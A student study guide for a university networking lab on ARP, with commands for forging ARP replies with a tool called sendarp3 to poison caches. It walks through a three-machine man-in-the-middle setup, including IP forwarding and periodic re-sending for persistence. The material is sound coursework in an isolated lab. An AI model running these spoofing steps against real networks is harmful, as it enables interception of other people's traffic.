# CMPE455 Lab 3 (ARP in Linux) — Study Guide for the Remaining Tasks

**Group:** Utku Helvacı (18000051), Ege Soykara (23331162)

This guide covers the tasks that were **not yet captured** in the report. For each one
it gives: the idea behind it, the exact commands for our setup, what to screenshot, and the
mistakes that usually cost points.

> **Status — all items resolved.** Tasks **B (Exp 7), C (Exp 8), D (Exp 9), and E (Exp 10)**
> are **DONE** and folded into the report (Exp 7's usage output is `task3missing.png`; Exp 8–10
> are in `second_lab/`). **Task A (Exp 3)** — the separate ARP-table-after-ping shot — was
> **intentionally skipped**; the resolved entry is already visible in the Experiment 2 ARP
> table, so the report no longer flags it as missing. The completed sections are kept below for
> reference, each marked ✅ with the addresses actually used.
>
> Second-session machines: Source `192.168.181.136`/`00:e0:4c:68:00:25`,
> Target `192.168.181.14`/`a4:0c:66:24:bb:eb`, Attacker `192.168.181.135`/`00:e0:4c:68:01:15`.

## Our lab environment (from the screenshots already taken)

| Role in screenshots | Hostname | Interface | IPv4 | MAC |
|---|---|---|---|---|
| Computer 1 (PC1) | cmpe135-ubuntu | `enp2s0` | 192.168.181.24 | `a4:0c:66:24:bb:fe` |
| Computer 2 (PC2) | cmpe135-ubuntu | `enp2s0` | 192.168.181.14 | `a4:0c:66:24:bb:eb` |

- `sendarp3` is already compiled and lives in `~/Downloads`. Recompile anytime with
  `gcc -o sendarp3 sendarp3.c`.
- Wireshark 4.6.4, capture interface `enp2s0`, display filter `arp`.
- `sudo` is passwordless on this machine.

> **Tip for every Wireshark screenshot:** apply the `arp` display filter, click the exact
> packet, and **expand the "Ethernet II" and "Address Resolution Protocol" trees** in the
> middle pane before capturing. The grader wants to see the fields, not just the packet list.

---

## ⏭️ Task A (SKIPPED) — Experiment 3: ARP table *after* ping

**What's missing:** a screenshot of the ARP cache *after* pinging, shown as a distinct step.

**Idea.** A `ping` to a host on the same subnet forces the kernel to resolve that host's MAC
via ARP first. So right after a successful ping, the destination appears (freshly) in the ARP
cache. Showing the cache *before* (entry absent/stale) and *after* (entry present) makes the
cause-and-effect visible.

**Commands (run on PC1):**

```bash
# 1. Clear the target entry so the "after" is unambiguous
sudo ip neigh flush dev enp2s0        # clears the whole cache on this interface
# (or just one entry:  sudo arp -d 192.168.181.14)

arp -n                                 # BEFORE — 192.168.181.14 should be gone/incomplete

ping -c 4 192.168.181.14               # forces ARP resolution

arp -n                                 # AFTER — 192.168.181.14 now shows its MAC
```

**Screenshot:** the terminal showing the `arp -n` **after** the ping (ideally the whole
sequence above in one terminal so before/after are both visible).

**Pitfalls:**
- If you *don't* flush first, the entry is already cached and nothing visibly changes.
- A `(incomplete)` entry means the host didn't answer — check the IP and that both PCs are up.

---

## ✅ Task B (DONE) — Experiment 7: `./sendarp3` usage/help output

**What's missing:** the screenshot of the program's **usage message** (run with no arguments).
Screenshot `7.png` shows a *full run*, not the help text.

**Idea.** `main()` checks `if (argc != 6)` and prints the usage line to `stderr`, then exits.
Running it with no parameters is the intended way to see how to call it.

**Commands:**

```bash
cd ~/Downloads
./sendarp3
```

Expected output:

```
Usage: ./sendarp3 <interface> <source_ip> <target_ip> <target_mac> <spoofed_mac>
Example: ./sendarp3 eth0 192.168.181.126 192.168.181.132 00:1f:d0:0f:98:77 00:11:22:33:44:55
```

**Screenshot:** the terminal showing exactly the two lines above.

**Pitfall:** no `sudo` is needed just to print usage (it exits before touching any socket).

---

## ✅ Task C (DONE) — Experiment 8: sending-host Wireshark + receiving-host before/after

**What's missing:** two things —
1. Wireshark output on the **sending host (PC1)** while the replies go out.
2. On the **receiving host (PC2):** ARP cache **before and after**, plus its Wireshark capture.

**Idea.** `sendarp3` emits 10 unsolicited ARP *replies* claiming that PC1's IP
(192.168.181.24) is at the dummy MAC `00:11:22:33:44:55`. ARP is stateless, so a host that
receives a reply may overwrite its cache entry — that is the poisoning.

### On PC1 (sending host)

```bash
# Terminal (as sudo, in ~/Downloads):
sudo ./sendarp3 enp2s0 192.168.181.24 192.168.181.14 a4:0c:66:24:bb:eb 00:11:22:33:44:55
```

- Before running it, start Wireshark on `enp2s0` with filter `arp`.
- **Screenshot:** Wireshark showing the 10 outgoing ARP replies *and* the terminal with the
  `Sent 42 bytes (ARP reply n/10)` lines (one combined screenshot is ideal).

### On PC2 (receiving host)

```bash
arp -n                      # BEFORE — note the entry for 192.168.181.24 (real MAC ...bb:fe)
# ... now PC1 runs sendarp3 ...
arp -n                      # AFTER  — 192.168.181.24 should now show 00:11:22:33:44:55
```

- Also run Wireshark on PC2 (`arp` filter) to capture the incoming replies.
- **Screenshot:** PC2's terminal showing `arp -n` before and after (the changed MAC), plus
  PC2's Wireshark capture.

**Question to answer (already in the report):** *How is ARP spoofing made?* — by sending
forged ARP replies that bind a chosen MAC to someone else's IP; stateless ARP caches accept
them and update.

**Pitfalls:**
- **The cache may not change on modern Linux.** The kernel often only *updates an existing*
  entry from an unsolicited reply, and `arp_accept`/locktime can suppress it. Make it reliable:
  ```bash
  # On PC2, make sure an entry exists first, then let PC1 spoof:
  ping -c 1 192.168.181.24
  # If it still won't update, on PC2 temporarily:
  sudo sysctl -w net.ipv4.conf.enp2s0.arp_accept=1
  ```
- Keep both Wireshark captures short so the ARP packets are easy to find.

---

## ✅ Task D (DONE) — Experiment 9: dedicated ARP **reply** and ARP **spoofing-reply** packet screenshots

**What's missing:** the report filled the Ethernet/ARP field tables, but two *packet*
screenshots were derived rather than captured:
1. a normal **ARP reply** packet (fields expanded), and
2. an **ARP spoofing reply** packet (fields expanded).

**Idea.** You capture one real reply and one forged reply and read every field straight from
Wireshark's dissector, then transcribe them into the tables (already prepared in the report —
just confirm the values match your capture).

### Normal ARP reply

```bash
# PC1, with Wireshark running (filter: arp)
sudo arp -d 192.168.181.14
ping -c 1 192.168.181.14      # triggers request + reply
```

In Wireshark click the **reply** packet (`192.168.181.14 is at a4:0c:66:24:bb:eb`), expand
**Ethernet II** and **Address Resolution Protocol (reply)**, then screenshot.

### ARP spoofing reply

```bash
# PC1, with Wireshark running (filter: arp)
sudo ./sendarp3 enp2s0 192.168.181.24 192.168.181.14 a4:0c:66:24:bb:eb 00:11:22:33:44:55
```

Click one of the forged reply packets. In the ARP tree, **Sender MAC address** should read
`00:11:22:33:44:55` while **Sender IP** is `192.168.181.24` — that mismatch *is* the spoof.
Expand the trees and screenshot.

**What to confirm against the report tables:**

| Field | Normal reply | Spoofing reply |
|---|---|---|
| Opcode (OPER) | `0x0002` (reply) | `0x0002` (reply) |
| Sender MAC (SHA) | `a4:0c:66:24:bb:eb` | `00:11:22:33:44:55` (forged) |
| Sender IP (SPA) | 192.168.181.14 | 192.168.181.24 |
| Target MAC (THA) | `a4:0c:66:24:bb:fe` | `a4:0c:66:24:bb:eb` |
| Target IP (TPA) | 192.168.181.24 | 192.168.181.14 |

**Pitfall:** the HTYPE/PTYPE/HLEN/PLEN fields are identical for request, reply, and spoofed
reply (`0x0001 / 0x0800 / 6 / 4`). Only the opcode and the address fields differ.

---

## ✅ Task E (DONE) — Experiment 10: Man-in-the-middle with **3 PCs**

**What's missing:** the entire experiment — it needs a third machine. Required screenshots:
ARP caches **before** on source/target/attacker, the two program launches with Wireshark on
the attacker, and ARP caches **after** on all three.

**Idea.** The attacker poisons *both* victims at once:
- tell the **Source** that the **Target's IP** is at the **Attacker's MAC**, and
- tell the **Target** that the **Source's IP** is at the **Attacker's MAC**.

Now each victim sends the other's traffic to the attacker. If the attacker **forwards** it on,
it's a true man-in-the-middle; if not, it's just a denial of service.

### Roles (fill in your third machine's real values)

| Role | IP | MAC |
|---|---|---|
| Attacker (you run from here) | `ATTACKER_IP` | `ATTACKER_MAC` |
| Source PC | `SOURCE_IP` | `SOURCE_MAC` |
| Target PC | `TARGET_IP` | `TARGET_MAC` |

Get each value with `ifconfig` / `ip addr` on that machine, or `arp -n` on the attacker.

### Step 1 — Modify the program to send **1** reply

The lab asks for a single reply per launch (cleaner screenshots). Edit `sendarp3.c`:

```c
#define SEND_COUNT 1      // was 10
```

Recompile: `gcc -o sendarp3 sendarp3.c`

> For a *persistent* MITM the cache entries time out, so in practice you re-send periodically
> (e.g. loop the command every few seconds). Send-1 is just for the required screenshot.

### Step 2 — Enable forwarding on the attacker (so it's MITM, not DoS)

```bash
sudo sysctl -w net.ipv4.ip_forward=1
```

### Step 3 — Capture the "before" state

On **each** of the three PCs:

```bash
arp -n          # screenshot each one  (3 "before" screenshots)
```

### Step 4 — Launch the two poisonings from the attacker

Recall the argument order: `./sendarp3 <interface> <source_ip> <target_ip> <target_mac> <spoofed_mac>`
— it sends the reply *"source_ip is at spoofed_mac"* to the host identified by
`target_ip`/`target_mac`.

```bash
# (a) Poison the SOURCE PC: make it believe TARGET_IP is at the attacker
sudo ./sendarp3 enp2s0  TARGET_IP  SOURCE_IP  SOURCE_MAC  ATTACKER_MAC

# (b) Poison the TARGET PC: make it believe SOURCE_IP is at the attacker
sudo ./sendarp3 enp2s0  SOURCE_IP  TARGET_IP  TARGET_MAC  ATTACKER_MAC
```

Run Wireshark (`arp` filter) on the attacker during both.
**Screenshots:** each command's terminal output **with** the Wireshark capture (2 screenshots).

*Worked example (matching the format in the lab sheet):* if Source = .159 (`C9:AE`),
Target = .158 (`D1:19`), Attacker = .154 (`ED:15`):

```bash
sudo ./sendarp3 enp2s0 192.168.181.158 192.168.181.159 D0:27:88:21:C9:AE D0:27:88:2F:ED:15  # to source
sudo ./sendarp3 enp2s0 192.168.181.159 192.168.181.158 D0:27:88:21:D1:19 D0:27:88:2F:ED:15  # to target
```

### Step 5 — Capture the "after" state

On **each** of the three PCs:

```bash
arp -n          # screenshot each one  (3 "after" screenshots)
```

On the **Source**, the Target's IP should now point at the **Attacker's MAC**; on the
**Target**, the Source's IP should point at the **Attacker's MAC**. The attacker's own cache
still holds the two real MACs.

### Step 6 — Fill the Ethernet/ARP field tables

For each of the two forged replies, fill **MAC destination, MAC source, Ethertype** (Ethernet
frame) and **all ARP fields** using the structures from Experiment 9. The report already has
the empty table layout — copy the Exp-9 format and plug in these three PCs' addresses.

### Doing Experiment 10 with Docker (if no third physical PC)

Since Docker is installed, three containers on one user-defined bridge can play the three
roles. This is a valid way to produce the captures if a third lab PC isn't available — confirm
with the assistant that a Docker-based Exp 10 is acceptable for submission.

```bash
# One bridge network, three Ubuntu containers with the privileges ARP needs
docker network create --subnet 172.30.0.0/24 arplab

for n in source target attacker; do
  docker run -dit --name $n --network arplab \
    --cap-add=NET_ADMIN --cap-add=NET_RAW ubuntu:22.04
  docker exec $n bash -lc 'apt-get update && apt-get install -y iproute2 net-tools iputils-ping gcc tcpdump'
done

# Copy sendarp3.c into the attacker and build it
docker cp ~/Downloads/sendarp3.c attacker:/root/
docker exec attacker bash -lc 'cd /root && gcc -o sendarp3 sendarp3.c'

# Find each container's IP/MAC, then run the same two sendarp3 commands from "attacker".
docker exec source  ip -br addr
docker exec target  ip -br addr
docker exec attacker ip -br addr
```

Inside the attacker container the interface is usually `eth0` (not `enp2s0`). Use `tcpdump -i
eth0 arp -n` (or Wireshark on the host's `br-*` bridge) to capture, and `arp -n` inside each
container for the before/after tables.

**Pitfalls:**
- Without `net.ipv4.ip_forward=1` on the attacker the victims lose connectivity — that's the
  DoS symptom, and a classic exam question ("why did the network break?").
- Entries expire; if the "after" screenshot shows the real MAC again, re-send and re-check
  promptly.
- Use the **wired** interface name that starts with `e` (here `enp2s0`); inside Docker it's
  `eth0`.

---

## Quick checklist

- [~] **A — Exp 3:** `arp -n` after ping (flush first)  ← skipped (covered by Exp 2 table)
- [x] **B — Exp 7:** `./sendarp3` usage output  (captured: task3missing.png)
- [x] **C — Exp 8:** sending-host Wireshark; receiving-host `arp -n` before/after + Wireshark
- [x] **D — Exp 9:** expanded **ARP reply** packet + expanded **ARP spoofing reply** packet
- [x] **E — Exp 10:** 3× `arp -n` before, 2× launch+Wireshark, 3× `arp -n` after, 2 field tables

Drop the new screenshots into the folder and they can go straight into the report.
